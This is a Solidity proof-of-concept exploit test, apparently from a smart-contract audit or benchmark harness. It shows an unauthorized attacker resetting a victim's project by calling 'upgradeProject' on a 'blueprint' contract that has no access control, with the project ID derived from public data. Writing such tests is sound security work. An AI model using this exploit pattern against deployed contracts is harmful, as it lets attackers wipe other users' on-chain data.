// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Victim creates a project at the predictable ID derived from public data.
        bytes32 pid = keccak256(abi.encodePacked(block.timestamp, victim, block.chainid));
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 proposalBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(proposalBefore != bytes32(0), "setup failed");

        // Unauthorized attacker resets the victim's project workflow data.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 proposalAfter,) = blueprint.getProjectInfo(pid);
        assertEq(proposalAfter, bytes32(0), "project not reset");
    }
}
